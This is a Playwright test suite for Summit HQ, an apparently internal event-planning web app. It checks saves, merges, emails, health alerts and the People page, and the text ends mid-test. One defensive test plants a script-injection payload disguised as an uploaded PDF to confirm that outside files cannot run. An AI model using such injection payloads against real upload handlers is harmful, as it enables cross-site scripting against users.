// Summit HQ checks. Run with:  npm test   (or: node tests/run.js)
// Every check opens the page against a pretend relay with sample data, so nothing real is
// read or changed. The run fails (exit code 1) if any check fails; GitHub then emails the
// person who uploaded the change.
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const { chromium } = require('playwright');
const { open, NOW, ROOT } = require('./harness');

const results = [];
let browser;
const only = process.argv.slice(2);
/* Jonna, Dec 15, 2026: "everyone is used to seeing updates happen within minutes". GitHub runs
   the checks in parallel parts: SHARD=k/n runs every n-th check starting at the k-th (1-based),
   so the parts together run each check exactly once. Unset, every check runs, as before. */
const SHARD = /^(\d+)\/(\d+)$/.exec(process.env.SHARD || '');
let seq = 0;

async function check(name, fn) {
  const my = seq++;
  if (SHARD && my % +SHARD[2] !== +SHARD[1] - 1) return;
  if (only.length && !only.some(o => name.toLowerCase().includes(o.toLowerCase()))) return;
  const t0 = Date.now();
  try { await fn(); results.push({ name, ok: true, ms: Date.now() - t0 }); console.log('  PASS  ' + name + '  (' + Math.round((Date.now() - t0) / 1000) + 's)'); }
  catch (e) { results.push({ name, ok: false, why: e.message }); console.log('  FAIL  ' + name + '\n        ' + String(e.message).split('\n').join('\n        ')); }
}
function expect(cond, msg) { if (!cond) throw new Error(msg); }
const noErrors = (errs, where) => expect(!errs.length, 'Page errors' + (where ? ' on ' + where : '') + ':\n' + errs.join('\n'));
const minsAgo = m => new Date(new Date(NOW).getTime() - m * 60000).toISOString();

(async () => {
  browser = await chromium.launch();
  const opts = o => Object.assign({ browser }, o || {});

  /* 1. Every script on every page reads as valid JavaScript */
  await check('Help text loads from help.html when Help opens', async () => {
    const s = await open(opts());
    expect(await s.page.evaluate(() => document.querySelectorAll('#app-help details.hp-sec').length) === 0, 'Help text should not be in the page until Help opens');
    await s.page.evaluate(() => window.__hqGo('help')); await s.page.waitForTimeout(1500);
    const n = await s.page.evaluate(() => ({ secs: document.querySelectorAll('#app-help details.hp-sec').length, who: document.querySelectorAll('#app-help .hp-who:not([hidden])').length }));
    expect(n.secs > 5 && n.who === 1, 'Help did not load or bind: ' + JSON.stringify(n));
  });

  await check('Every page script parses', async () => {
    const bad = [];
    for (const f of fs.readdirSync(ROOT).filter(f => f.endsWith('.html') && f !== 'help.html')) {
      const html = fs.readFileSync(path.join(ROOT, f), 'utf8');
      const re = /<script(?![^>]*\bsrc=)([^>]*)>([\s\S]*?)<\/script>/g; let m, i = 0;
      while ((m = re.exec(html))) {
        i++; if (/type=["'](?!text\/javascript|module)/.test(m[1])) continue;
        try { new vm.Script(m[2], { filename: f + ' script ' + i }); } catch (e) { bad.push(f + ' script ' + i + ': ' + e.message); }
      }
    }
    expect(!bad.length, bad.join('\n'));
  });

  /* 1b. Every page's tab icon is the shared mismo.org one, and nothing else (CN-030, Nov 25) */
  await check('Every page has the shared mismo.org tab icon and no other', async () => {
    const ICON = '<link rel="icon" type="image/png" sizes="48x48" href="https://resources.mismo.org/assets/favicon-48x48.png">';
    const bad = [];
    for (const f of fs.readdirSync(ROOT).filter(f => f.endsWith('.html') && f !== 'help.html')) {
      const html = fs.readFileSync(path.join(ROOT, f), 'utf8');
      const head = (html.match(/<head>([\s\S]*?)<\/head>/i) || [])[1] || '';
      const icons = head.match(/<link\b[^>]*\brel=["']?(?:shortcut )?icon\b[^>]*>/gi) || [];
      if (icons.length !== 1 || icons[0] !== ICON) bad.push(f + ': ' + (icons.join(' ') || 'no icon line'));
      if (/favicon|rel\s*=\s*['"](?:shortcut )?icon|\.rel\s*=\s*['"](?:shortcut )?icon/i.test(html.replace(ICON, ''))) bad.push(f + ': another icon is set somewhere on the page');
    }
    expect(!bad.length, bad.join('\n'));
  });

  /* 1c. The masthead is Certification Management's to the pixel (CN-053, Nov 26): the logo box
        in the same spot as every MISMO tool, the left menu and sticky bars under a 68px bar
        (55px on a phone), and the old December hat gone */
  await check('Masthead matches Certification Management on a wide screen and a phone', async () => {
    const html = fs.readFileSync(path.join(ROOT, 'index.html'), 'utf8');
    expect(!/class="santa"|\.santa\b|mismo-hat|data-season/.test(html), 'the old December hat (.santa, #mismo-hat, data-season) is still in the page');
    const bad = [];
    for (const v of [{ w: 1440, h: 900, bar: 68, plate: [22, 13, 42], logo: 24, rule: 42, name: 16 },
                     { w: 390, h: 844, bar: 55, plate: [16, 11, 33], logo: 19, rule: 33, name: 13 }]) {
      const s = await open(opts({ w: v.w, h: v.h }));
      await s.page.evaluate(() => window.__hqGo('ros')); await s.page.waitForTimeout(1200);
      const m = await s.page.evaluate(() => {
        const r = sel => { const e = document.querySelector(sel); if (!e) return null; const b = e.getBoundingClientRect(); return { x: b.left, y: b.top, w: b.width, h: b.height }; };
        const nm = getComputedStyle(document.querySelector('.hqtop .hqname'));
        const pl = getComputedStyle(document.querySelector('.logoplate'));
        return { top: r('.hqtop'), plate: r('.logoplate'), logo: r('.logoplate .wordmark'), rule: r('.hqtop .mastrule'), rail: r('.hq.rail'),
          viewbar: getComputedStyle(document.querySelector('#viewbar') || document.body).top,
          name: [nm.fontSize, nm.fontWeight, nm.color], radius: pl.borderRadius, plateShadow: pl.boxShadow,
          barShadow: getComputedStyle(document.querySelector('.hqtop')).boxShadow, ruleBg: getComputedStyle(document.querySelector('.hqtop .mastrule')).backgroundColor };
      });
      const at = v.w + 'px: ';
      if (Math.round(m.top.h) !== v.bar || Math.round(m.top.y) !== 0 || Math.round(m.top.x) !== 0) bad.push(at + 'bar ' + JSON.stringify(m.top));
      if (Math.round(m.plate.x) !== v.plate[0] || Math.round(m.plate.y) !== v.plate[1] || Math.round(m.plate.h) !== v.plate[2]) bad.push(at + 'logo box ' + JSON.stringify(m.plate));
      if (Math.round(m.logo.h) !== v.logo) bad.push(at + 'logo ' + JSON.stringify(m.logo));
      if (Math.round(m.rule.w) !== 1 || Math.round(m.rule.h) !== v.rule || Math.round(m.rule.x - (m.plate.x + m.plate.w)) !== (v.w > 560 ? 14 : 11)) bad.push(at + 'divider ' + JSON.stringify(m.rule));
      if (m.name[0] !== v.name + 'px' || m.name[1] !== '500' || m.name[2] !== 'rgb(148, 200, 233)') bad.push(at + 'name ' + m.name.join(' '));
      if (m.radius !== '5px' || !/rgba\(80, 164, 219, 0\.35\) 0px 1px 0px/.test(m.plateShadow)) bad.push(at + 'logo box corners/line ' + m.radius + ' ' + m.plateShadow);
      if (!/rgba\(80, 164, 219, 0\.28\) 0px 1px 0px/.test(m.barShadow) || m.ruleBg !== 'rgba(80, 164, 219, 0.4)') bad.push(at + 'bar line/divider colour ' + m.barShadow + ' ' + m.ruleBg);
      if (Math.round(m.rail.y) !== v.bar) bad.push(at + 'the left menu starts at ' + m.rail.y + ', not under the bar');
      if (m.viewbar !== v.bar + 'px') bad.push(at + 'the Run of Show strip sticks at ' + m.viewbar);
      noErrors(s.errs, v.w + 'px'); await s.close();
    }
    expect(!bad.length, bad.join('\n'));
  });

  /* 2. Every tab opens with no errors */
  await check('Every tab opens without errors', async () => {
    const s = await open(opts());
    const broken = [];
    for (const tab of ['ros', 'grid', 'gs', 'wk', 'people', 'reg', 'specs', 'resume', 'trunk', 'help']) {
      const before = s.errs.length;
      await s.page.evaluate(t => window.__hqGo(t), tab);
      await s.page.waitForTimeout(1500);
      const shown = await s.page.evaluate(t => { const el = document.getElementById('app-' + t); return !!el && !el.hidden && el.offsetParent !== null; }, tab);
      if (!shown) broken.push(tab + ': did not show');
      if (s.errs.length > before) broken.push(tab + ': ' + s.errs.slice(before).join(' | '));
    }
    await s.close();
    expect(!broken.length, broken.join('\n'));
  });

  /* 3. Saving: a change reaches the relay and comes back after a reload; a big document is
        split into parts and put back together */
  await check('Saves reach the relay and come back, big ones in parts', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('tasks/zz-test').set({ task: 'Check Task', owner: 'Test Person', status: 'Not Started', scope: 'This Summit Only' });
      await db.doc('archive/zz-big').set({ blob: 'x'.repeat(2100000) }); });
    await s.page.waitForTimeout(3500);
    expect(s.store.ros.docs['tasks/zz-test'], 'the task was not written to the Run of Show file');
    expect(Object.keys(s.store).some(k => /^arch-zz-big--/.test(k)), 'the big document was not written in parts');
    await s.page.reload(); await s.page.waitForTimeout(4500);
    const back = await s.page.evaluate(async () => { const db = await window.claude.use('db');
      const a = await db.doc('tasks/zz-test').get(), b = await db.doc('archive/zz-big').get();
      return [a.exists && a.data().task, b.exists && b.data().blob.length]; });
    expect(back[0] === 'Check Task', 'the task did not come back after a reload');
    expect(back[1] === 2100000, 'the big document came back as ' + back[1] + ' characters');
    noErrors(s.errs); await s.close();
  });

  /* 4. Two people changing different things on the same record both keep their change */
  await check('Two changes to one record merge', async () => {
    const s = await open(opts());
    const r = await s.page.evaluate(async () => { const db = await window.claude.use('db');
      const id = Object.keys(window.__hqRelay.files.ros.server.docs).find(k => k.startsWith('tasks/'));
      return id; });
    s.external('ros', st => { st.ros.docs[r] = Object.assign({}, st.ros.docs[r], { owner: 'Someone Else' }); });   /* saved meanwhile elsewhere */
    await s.page.evaluate(async id => { const db = await window.claude.use('db'); await db.doc(id).update({ status: 'Complete' }); }, r);
    await s.page.waitForTimeout(3500);
    const d = s.store.ros.docs[r];
    expect(d.status === 'Complete', 'this page\'s change was lost');
    expect(d.owner === 'Someone Else', 'the other person\'s change was overwritten');
    await s.close();
  });

  /* 5. Session details belong to the summit they were changed in */
  await check('Session details are kept per summit', async () => {
    const store = { schedule: { docs: { 'schedule/summits': { sessionEdits: { bod: { notes: 'Shared note', av: 'Rally' } } } } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('grid')); await s.page.waitForTimeout(2500);
    await s.page.evaluate(() => window.__agentApply.setEdit('bod', { av: 'Winter AV', notes: 'Winter note' })); await s.page.waitForTimeout(800);
    await s.page.evaluate(() => window.__scheduleSetVenue('slc')); await s.page.waitForTimeout(1500);
    await s.page.evaluate(() => window.__agentApply.setEdit('bod', { av: 'Spring AV' })); await s.page.waitForTimeout(1500);
    await s.page.evaluate(() => window.__scheduleSetVenue('nola')); await s.page.waitForTimeout(1500);
    const d = await s.page.evaluate(async () => { const db = await window.claude.use('db'); const x = (await db.doc('schedule/summits').get()).data();
      const v = id => (x.venues.find(v => v.id === id).sessEdits || {}).bod || {}; return { nola: v('nola'), slc: v('slc') }; });
    expect(d.nola.av === 'Winter AV' && d.slc.av === 'Spring AV', 'AV was not kept per summit: ' + JSON.stringify(d));
    noErrors(s.errs); await s.close();
  });

  /* 6. A summit that is over keeps its Run of Show, and Past Summits shows it */
  await check('Past Summits keeps a finished summit\'s Run of Show', async () => {
    const s = await open(opts());
    s.store.ros.docs['summits/f2026'] = { name: 'Fall Summit 2026', start: '2026-09-14', end: '2026-09-17', venue: 'Old Hotel', order: 6 };
    s.store.ros.docs['meta/config'].activeSummitId = 'f2026';
    s.store.ros.docs['notes/n1'] = { text: 'Old note from fall', createdAt: '2026-09-01T10:00:00Z', taskId: '' };
    await s.page.reload(); await s.page.waitForTimeout(6000);
    await s.page.evaluate(() => window.__hqGo('ros')); await s.page.waitForTimeout(1500);
    for (const v of ['slc', 'nola']) {
      await s.page.evaluate(v => { const p = document.getElementById('venue-pick'); p.value = v; p.dispatchEvent(new Event('change', { bubbles: true })); }, v);
      await s.page.waitForTimeout(2500);
    }
    expect(Object.keys(s.store).some(k => /arch-ros-f2026/.test(k)), 'no record was kept for the finished summit');
    await s.page.evaluate(() => document.getElementById('cgPast').click()); await s.page.waitForTimeout(1500);
    const txt = await s.page.evaluate(() => { const m = document.getElementById('ros-past'); return m ? m.innerText : ''; });
    expect(/Fall Summit 2026/.test(txt) && /Old note from fall/.test(txt), 'Past Summits did not show the kept record');
    noErrors(s.errs); await s.close();
  });

  /* 7. The Board and MISMO Team emails draw for another summit */
  await check('Board and MISMO Team emails draw', async () => {
    const store = { resume: { docs: { 'resume/slc': { details: { hotelName: 'Sample Hotel' } } } },
      'team-travel': { docs: { 'team-travel/slc': { order: ['a'], ppl: { a: { n: 'Test Person', e: 'tester@example.org', role: 'staff' } } } } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(2000);
    await s.page.evaluate(() => { const p = document.getElementById('venue-pick'); p.value = 'slc'; p.dispatchEvent(new Event('change', { bubbles: true })); });
    await s.page.waitForTimeout(4000);
    const card = t => s.page.evaluate(t => { const c = [...document.querySelectorAll('.psec')].find(c => new RegExp(t).test(c.querySelector('.psec-hd').textContent)); c.querySelector('.psec-hd').click(); }, t);
    await card('Board of Directors'); await s.page.waitForTimeout(1200);
    await s.page.evaluate(() => [...document.querySelectorAll('.bd-top .btn')].find(b => /Ask In Person/.test(b.textContent)).click()); await s.page.waitForTimeout(1500);
    const board = await s.page.evaluate(() => { const f = document.querySelector('#bd-ask iframe'); return f ? new DOMParser().parseFromString(f.srcdoc, 'text/html').body.innerText : ''; });
    expect(/Spring Summit/.test(board) && /In Person/i.test(board), 'the Board email did not draw for the Spring Summit');
    await s.page.evaluate(() => document.querySelector('#bd-ask .se-x').click());
    /* Nov 21: a friendly nudge for a board member asked who has not answered */
    const bm = await s.page.evaluate(async () => { const m = window.__desk.board().find(b => /@/.test(b.e)); const db = await window.claude.use('db');
      const ref = db.doc('board/slc'); const cur = (await ref.get()).data() || {}; await ref.set(Object.assign({}, cur, { ask: { [m.id]: { tok: 'nudgetok1', at: '2026-10-20T15:00:00Z', by: 'Jonna' } } })); return m; });
    await s.page.waitForTimeout(2500);
    const nbtn = await s.page.evaluate(() => { const b = [...document.querySelectorAll('.bd-top .btn')].find(x => /Friendly Nudge/.test(x.textContent)); return b ? { t: b.textContent, d: b.disabled } : null; });
    expect(nbtn && !nbtn.d && /\(1\)/.test(nbtn.t), 'the Friendly Nudge button is missing or off: ' + JSON.stringify(nbtn));
    await s.page.evaluate(() => [...document.querySelectorAll('.bd-top .btn')].find(x => /Friendly Nudge/.test(x.textContent)).click()); await s.page.waitForTimeout(1500);
    const nprev = await s.page.evaluate(() => { const f = document.querySelector('#bd-ask iframe'); return f ? new DOMParser().parseFromString(f.srcdoc, 'text/html').body.innerText : ''; });
    expect(/friendly nudge/i.test(nprev) && /nudgetok1/.test(await s.page.evaluate(() => document.querySelector('#bd-ask iframe').srcdoc)), 'the nudge did not draw with their own buttons');
    for (let i = 0; i < 2; i++) { await s.page.evaluate(() => [...document.querySelectorAll('#bd-ask .se-acts .btn')].find(b => /Send the Nudge/.test(b.textContent) || /Click Again/.test(b.textContent)).click()); await s.page.waitForTimeout(800); }
    await s.page.waitForTimeout(2000);
    const nq = (((s.store['feed-speaker-email'] || {}).doc || {}).requests || []).find(r => /^bdn-/.test(r.id));
    expect(nq && nq.to === bm.e && /Friendly Nudge/.test(nq.subject), 'the nudge was not queued to the board member: ' + JSON.stringify(nq && { to: nq.to, subject: nq.subject }));
    const bd = await s.page.evaluate(async id => { const db = await window.claude.use('db'); return ((await db.doc('board/slc').get()).data().ask || {})[id]; }, bm.id);
    expect(bd && bd.at === '2026-10-20T15:00:00Z' && (bd.nudges || []).length === 1, 'the nudge was not noted on the member (the first ask must stay): ' + JSON.stringify(bd));
    await card('MISMO Team'); await s.page.waitForTimeout(2500);
    await s.page.evaluate(() => [...document.querySelectorAll('.tt-acts .btn')].find(b => /Ask for Travel/.test(b.textContent)).click()); await s.page.waitForTimeout(1800);
    const team = await s.page.evaluate(() => { const f = document.querySelector('#tt-ask iframe'); return f ? new DOMParser().parseFromString(f.srcdoc, 'text/html').body.innerText : ''; });
    expect(/arriving/i.test(team) && !/\[Test\]/.test(team), 'the MISMO Team email did not draw');
    noErrors(s.errs); await s.close();
  });

  /* 8. System Health: all clear with nothing stuck; red, with the bar, when a flow stops */
  await check('System Health spots a stopped flow', async () => {
    const s = await open(opts());
    let h = await s.page.evaluate(async () => (await window.__hqHealth.run()).rows.map(r => r.key + ':' + r.level));
    expect(!h.some(x => /:bad$/.test(x)), 'reported a problem with nothing wrong: ' + h.join(', '));
    await s.close();
    const store = {
      'feed-speaker-email': { doc: { requests: [{ id: 'r1', to: 'speaker@example.org', requestedAt: minsAgo(30) }] } },
      'feed-speaker-email-sent': { doc: { ids: [] } },
      'feed-speaker-reminders': { doc: { requests: [{ id: 'rem-x-2026-10-30', on: '2026-10-30', tok: 'abc', to: 'speaker@example.org' }] } },
    };
    const t = await open(opts({ store }));
    h = await t.page.evaluate(async () => (await window.__hqHealth.run()).rows.reduce((o, r) => (o[r.key] = r.level, o), {}));
    expect(h.sem === 'bad', 'a stuck speaker email was not flagged');
    expect(h.rem === 'bad', 'a missed reminder was not flagged');
    /* CN-120: no bar across the page and no dot for staff; the problem says since when */
    const seen = await t.page.evaluate(() => { const d = document.querySelector('#hh-btn .hh-dot');
      return { bar: !!document.getElementById('hh-bar'), dot: d ? (d.hidden ? '' : d.className) : 'none',
        sem: (window.__hqHealth.last().rows.find(r => r.key === 'sem') || {}).since || '', rem: (window.__hqHealth.last().rows.find(r => r.key === 'rem') || {}).since || '' }; });
    expect(!seen.bar, 'a bar was put across the page for a background problem');
    expect(seen.dot === '', 'staff (not Jonna) were shown the System Health dot: ' + seen.dot);
    expect(seen.sem && seen.rem === '2026-10-30', 'a problem did not say since when: ' + JSON.stringify(seen));
    noErrors(t.errs); await t.close();
    const j = await open(opts({ store, email: 'jcritchley@mismo.org' }));
    await j.page.evaluate(async () => { await window.__hqHealth.run(); });
    const jd = await j.page.evaluate(() => { const d = document.querySelector('#hh-btn .hh-dot'); return d && !d.hidden ? d.className : ''; });
    expect(/\bbad\b/.test(jd), 'Jonna did not see the red System Health dot: ' + jd);
    expect(!(await j.page.evaluate(() => !!document.getElementById('hh-bar'))), 'a bar was put across the page for Jonna');
    noErrors(j.errs); await j.close();
    /* New Speakers to Register goes by the flow's 5:43 AM run (Jonna, Nov 25): a speaker added after
       the last weekday run is just waiting; one added before it and never sent is flagged */
    const u = await open(opts({ store: {
      'feed-speaker-adds': { doc: { adds: [
        { id: 'sa-old', name: 'Olive Older', addedAt: minsAgo(60 * 24 * 4) },
        { id: 'sa-new', name: 'Nina Newer', addedAt: minsAgo(60 * 24 * 2) }] } },
      'feed-speaker-adds-sent': { doc: { ids: [] } } } }));
    const rows = await u.page.evaluate(async () => (await window.__hqHealth.run()).rows.filter(r => r.key === 'add').map(r => JSON.stringify(r)));
    expect(rows.length === 1 && /"bad"/.test(rows[0]) && /1 speaker was/.test(rows[0]) && /Olive Older/.test(rows[0]) && !/Nina Newer/.test(rows[0]),
      'the New Speakers to Register check is wrong: ' + rows.join(' '));
    noErrors(u.errs); await u.close();
  });

  /* CN-277 (Dec 6, 2026): Storage measures bytes as stored and warns past 70% of the relay's 1 MB (716,800 bytes) */
  await check('System Health Storage warns past 70% of 1 MB', async () => {
    const ros = JSON.parse(fs.readFileSync(path.join(__dirname, 'sample-ros.json'), 'utf8'));
    const s = await open(opts());
    let r = await s.page.evaluate(async () => (await window.__hqHealth.run()).rows.find(x => x.key === 'store'));
    await s.close();
    expect(r && r.level === 'ok', 'a small file was not ok: ' + JSON.stringify(r));
    ros.docs['notes/big'] = { text: 'x'.repeat(705000) };   // about 722,000 bytes as stored
    const t = await open(opts({ store: { ros } }));
    r = await t.page.evaluate(async () => (await window.__hqHealth.run()).rows.find(x => x.key === 'store'));
    await t.close();
    expect(r && r.level === 'warn' && /over the 70% line/.test(r.line) && /KB/.test(r.line), 'a file over 716,800 bytes was not a warning: ' + JSON.stringify(r));
    expect(!/Perry/.test(r.line), 'the Storage line still names Perry: ' + r.line);
  });

  /* 9. Errors are caught and logged for the team */
  await check('Errors reach the team log', async () => {
    const s = await open(opts());
    await s.page.evaluate(() => { const b = document.createElement('button'); b.id = 'zz-throw';
      b.addEventListener('click', () => { throw new Error('Deliberate test error'); }); document.body.appendChild(b); b.click(); });
    await s.page.waitForTimeout(500);
    expect((await s.page.evaluate(() => (window.__hqErrs || []).length)) > 0, 'the error was not caught');
    s.errs.length = 0;
    await s.page.clock.runFor(65000).catch(() => {});
    await s.page.waitForTimeout(2500);
    const log = s.store['feed-health-log'];
    expect(log && log.doc && log.doc.entries.some(e => /Deliberate test error/.test(e.msg)), 'the error was not written to the team log');
    await s.close();
  });

  /* 10. A file sent in from outside (the speaker form, or by email) can never run inside
         Summit HQ: a "PDF" that is really a web page is not shown, a real PDF is */
  await check('Files sent in from outside cannot run in Summit HQ', async () => {
    const b64 = x => Buffer.from(x).toString('base64');
    const store = {
      'feed-si-evtok': { doc: { bioFile: b64('<script>parent.__pwned=1;window.__pwned=1</script>'), bioFileType: 'text/html' } },
      'feed-si-oktok': { doc: { bioFile: b64('%PDF-1.4\n%sample\n'), bioFileType: 'application/pdf' } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/zz-evil').set({ i: 'zz-evil', n: 'Zz Evil', e: 'evil@example.org', biofile: { tok: 'evtok', name: 'bio.pdf', type: 'text/html', src: 'form' } });
      await db.doc('people/zz-good').set({ i: 'zz-good', n: 'Zz Good', e: 'good@example.org', biofile: { tok: 'oktok', name: 'bio.pdf', type: 'application/pdf', src: 'form' } }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__peopleOpen('left')); await s.page.waitForTimeout(2000);
    const review = async id => {
      await s.page.evaluate(id => document.querySelector('.pp-row[data-id="' + id + '"] .pp-hd').click(), id); await s.page.waitForTimeout(1000);
      await s.page.evaluate(id => [...document.querySelectorAll('.pp-row[data-id="' + id + '"] .se-lnk')].find(b => /Review the File/.test(b.textContent)).click(), id);
      await s.page.waitForTimeout(1800);
      const n = await s.page.evaluate(() => document.querySelectorAll('#bio-modal iframe').length);
      await s.page.evaluate(() => { const m = document.getElementById('bio-modal'); if (m) m.remove(); });
      return n;
    };
    expect(await review('zz-evil') === 0, 'a web page sent in as a PDF was shown on the page');
    expect(!(await s.page.evaluate(() => window.__pwned)), 'a file sent in from outside ran inside Summit HQ');
    expect(await review('zz-good') === 1, 'a real PDF was not shown');
    await s.close();
  });

  /* 11. The speaker automations still feed the flows. These run in the background from the
         People page, so any change to that page must keep them: the weekly follow-up list
         (Speaker Reminders flow), the email-in map (Speaker Emailed Files flow), and the list
         for Bernie (New Speakers to Register flow). */
  await check('Speaker automations still feed the flows', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/zz-spk').set({ i: 'zz-spk', n: 'Pat Speaker', e: 'pat@example.org', t: 'CTO', c: 'Sample Co',
        st: { nola: { on: true, role: 'speaker', itok: 'zztok1', welcome: { at: '2026-10-28T15:00:00Z' } } } });
      /* Nov 21: put back on the summit after a follow-up day went by; that day's follow-up could never go */
      await db.doc('people/zz-back').set({ i: 'zz-back', n: 'Bo Back', e: 'bo@example.org', t: 'VP', c: 'Back Co',
        st: { nola: { on: true, role: 'speaker', itok: 'zztok2', welcome: { at: '2026-10-22T15:00:00Z' } } } }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(9000);
    const rem = (s.store['feed-speaker-reminders'] || {}).doc || {};
    const mine = (rem.requests || []).filter(r => r.person === 'zz-spk');
    expect(mine.length > 0, 'no weekly follow-up was written for a speaker still owing a bio and headshot');
    expect(mine.every(r => r.to === 'pat@example.org' && /Bio/.test(r.subject) && r.html), 'a follow-up was written without its address, subject or email');
    const back = (rem.requests || []).filter(r => r.person === 'zz-back').map(r => r.on);
    expect(back.length && back.every(d => d >= '2026-11-01'), 'a follow-up whose day had already gone was queued (it can never send): ' + JSON.stringify(back));
    const map = ((s.store['feed-speaker-mail-map'] || {}).doc || {}).speakers || [];
    expect(map.some(x => x.e === 'pat@example.org' && x.t === 'zztok1'), 'the speaker was not put on the email-in map');
    await s.page.evaluate(() => window.__speakerAdds.added('zz-spk')); await s.page.waitForTimeout(3000);
    const adds = ((s.store['feed-speaker-adds'] || {}).doc || {}).adds || [];
    expect(adds.some(a => a.person === 'zz-spk' && a.row), 'the speaker was not put on Bernie\'s list');
    noErrors(s.errs); await s.close();
  });

  /* 12. A MISMO Team member's travel form answer lands on their record */
  await check('Travel answers land on the right person', async () => {
    const store = {
      'team-travel': { docs: { 'team-travel/nola': { order: ['a'], ppl: { a: { n: 'Team Person', e: 't@example.org', role: 'staff', tok: 'tt1', sentAt: '2026-10-30T10:00:00Z' } } } } },
      'feed-team-travel-answers': { doc: { answers: [{ t: 'tt1', v: 'nola', going: 'yes', arr: '2027-01-10', dep: '2027-01-14', room: 'yes', park: 'no', notes: 'Late flight', at: '2026-10-31T10:00:00Z' }] } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(6000);
    const p = s.store['team-travel'].docs['team-travel/nola'].ppl.a;
    expect(p.arr === '2027-01-10' && p.dep === '2027-01-14' && p.notes === 'Late flight', 'the travel answer did not land on the person: ' + JSON.stringify(p));
    noErrors(s.errs); await s.close();
  });

  /* 13. The new People page: one row a person across their roles, a person opens on the
         right, and changes made there land in the same records the cards use */
  await check('New People page: one list, one place per person', async () => {
    const store = {
      'team-travel': { docs: { 'team-travel/nola': { order: ['pat-two'], ppl: { 'pat-two': { n: 'Pat Two', e: 'pat2@example.org', role: 'staff' } } } } },
      board: { docs: { 'board/nola': { att: {} } } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/pat-two').set({ i: 'pat-two', n: 'Pat Two', e: 'pat2@example.org', st: { nola: { on: true, role: 'speaker', steps: {} } } });
      await db.doc('people/old-timer').set({ i: 'old-timer', n: 'Olive Timer', e: 'olive@example.org', h: ['26f'], st: {} });
      localStorage.setItem('hq.people.v2', '1'); localStorage.setItem('hq.people.v2per', '0'); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(2500);
    const rows = await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-table tbody tr')].filter(r => /Pat Two/.test(r.innerText)).map(r => r.querySelector('.v2-roles').textContent));
    expect(rows.length === 1 && /Speaker/.test(rows[0]) && /MISMO Team/.test(rows[0]), 'a speaker on the MISMO Team was not one row with both roles: ' + JSON.stringify(rows));
    expect(!(await s.page.evaluate(() => /Olive Timer/.test(document.querySelector('#app-people .v2-table').innerText))), 'someone not on this summit showed in Everyone at This Summit');
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-count')].find(b => /Master List/.test(b.innerText)).click()); await s.page.waitForTimeout(800);
    expect(await s.page.evaluate(() => /Olive Timer/.test(document.querySelector('#app-people .v2-table').innerText)), 'the Master List box did not show the master list');
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-count')].find(b => /Everyone/.test(b.innerText)).click()); await s.page.waitForTimeout(800);
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-table tbody tr')].find(r => /Pat Two/.test(r.innerText)).click());
    await s.page.waitForTimeout(1500);
    const pane = await s.page.evaluate(() => document.body.classList.contains('paneon') && document.getElementById('hq-pane-t').textContent);
    expect(pane === 'Pat Two', 'the person did not open on the right');
    await s.page.fill('#hq-pane input[data-keep="v2tt-arr:pat-two"]', '2027-01-10'); await s.page.dispatchEvent('#hq-pane input[data-keep="v2tt-arr:pat-two"]', 'change');
    await s.page.waitForTimeout(2500);
    expect(s.store['team-travel'].docs['team-travel/nola'].ppl['pat-two'].arr === '2027-01-10', 'the arrival date typed in the panel was not saved to the team list');
    await s.page.evaluate(() => [...document.querySelectorAll('#hq-pane .tstep')].find(b => /Placed on a Session|Added to the agenda/.test(b.textContent)).click());
    await s.page.waitForTimeout(2500);
    const doc = await s.page.evaluate(async () => { const db = await window.claude.use('db'); return (await db.doc('people/pat-two').get()).data(); });
    expect(doc.st.nola.steps && doc.st.nola.steps.agenda, 'ticking a step in the panel was not saved');
    expect(await s.page.evaluate(() => document.body.classList.contains('paneon')), 'the panel closed itself after a save');
    await s.page.evaluate(() => { localStorage.setItem('hq.people.v2', '0'); localStorage.removeItem('hq.people.v2per'); });
    noErrors(s.errs); await s.close();
  });

  /* 14. The new People page comes a page at a time, and two records for one person merge */
  await check('New People page: pages and merging the same person', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      for (let k = 0; k < 25; k++) await db.doc('people/zz-' + k).set({ i: 'zz-' + k, n: 'Zed Person ' + String(k).padStart(2, '0'), st: { nola: { on: true, role: 'speaker' } } });
      await db.doc('people/linna-a').set({ i: 'linna-a', n: 'Linna', e: 'lzhu@example.org', c: 'Urban Institute', st: { nola: { prospect: true, invite: 'invited', inviteAt: '2026-11-04' } } });
      await db.doc('people/linna-b').set({ i: 'linna-b', n: 'Linna Zhu', c: 'Urban Institute', t: 'Principal', st: { nola: { prospect: true, pnote: 'Amy: Invite them', invite: 'accepted', inviteAt: '2026-11-03' } } });
      localStorage.setItem('hq.people.v2', '1'); localStorage.removeItem('hq.people.v2per'); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(2500);
    const n = () => s.page.evaluate(() => document.querySelectorAll('#app-people .v2-table tbody tr').length);
    expect(await n() === 20, 'the list did not start at 20 a page: ' + await n());
    expect(await s.page.evaluate(() => /Showing 1–20 of \d+/.test(document.querySelector('#app-people .v2-pager').innerText)), 'the page count line is missing');
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-pager button')].find(b => /Next/.test(b.textContent)).click()); await s.page.waitForTimeout(600);
